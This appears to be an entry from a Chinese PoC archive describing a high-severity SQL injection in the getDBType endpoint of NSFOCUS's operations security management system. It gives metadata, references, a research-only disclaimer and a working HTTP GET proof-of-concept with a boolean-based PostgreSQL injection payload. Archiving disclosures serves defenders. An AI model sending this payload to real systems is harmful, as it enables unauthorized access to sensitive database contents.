---
title: 绿盟运维安全管理系统 getDBType 存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 绿盟
product: 绿盟运维安全管理系统
published: '2025-11-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10303.html
biupoc_url: https://poc.biu.life/ti/IzIrW353uHvlEH8MznsFoJtmA2qlqwWZp24uMEEhKto82n_1nD_npcUgZgQyFJ8uvHTCF7IK4fKjElnhatOcizQ27GC4SJpQ6TxXWrqjZEyW2d3DZWCmVeE
references:
- https://www.gm7.org/archives/1189
- https://ddpoc.com/DVB-2025-10303.html
- https://blog.anhunsec.cn/fx/24.html
- https://cn-sec.com/archives/4652641.html
- https://www.nsfocus.com.cn/html/2023/592_0908/73.html
- https://xjzx.ccit.edu.cn/info/1013/2327.htm
---

# 绿盟运维安全管理系统 getDBType 存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IzIrW353uHvlEH8MznsFoJtmA2qlqwWZp24uMEEhKto82n_1nD_npcUgZgQyFJ8uvHTCF7IK4fKjElnhatOcizQ27GC4SJpQ6TxXWrqjZEyW2d3DZWCmVeE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：绿盟运维安全管理系统
- **收录日期**：2025-11-03
- **PoC 状态**：Public

## 描述

绿盟运维安全管理系统 getDBType 接口存在SQL注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。

## PoC

```http
GET /webconf/log/getDBType?cat=espc&sid=7473a85e535405e7bd991cb82b2f134c&sql=(SELECT+(CHR(126)%7C%7CCHR(126)%7C%7CCHR(122)%7C%7CCHR(107)%7C%7CCHR(113))%7C%7C(SELECT+(CASE+WHEN+(3788%3D3788)+THEN+1+ELSE+0+END))%3A%3Atext%7C%7C(CHR(113)%7C%7CCHR(112)%7C%7CCHR(112)%7C%7CCHR(113)%7C%7CCHR(113))) HTTP/1.1
```

独立文件：[`pocs/2025/2025_绿盟运维安全管理系统-getdbtype-存在sql注入漏洞.http`](../../pocs/2025/2025_绿盟运维安全管理系统-getdbtype-存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10303.html
- https://www.gm7.org/archives/1189
- https://ddpoc.com/DVB-2025-10303.html
- https://blog.anhunsec.cn/fx/24.html
- https://cn-sec.com/archives/4652641.html
- https://www.nsfocus.com.cn/html/2023/592_0908/73.html
- https://xjzx.ccit.edu.cn/info/1013/2327.htm
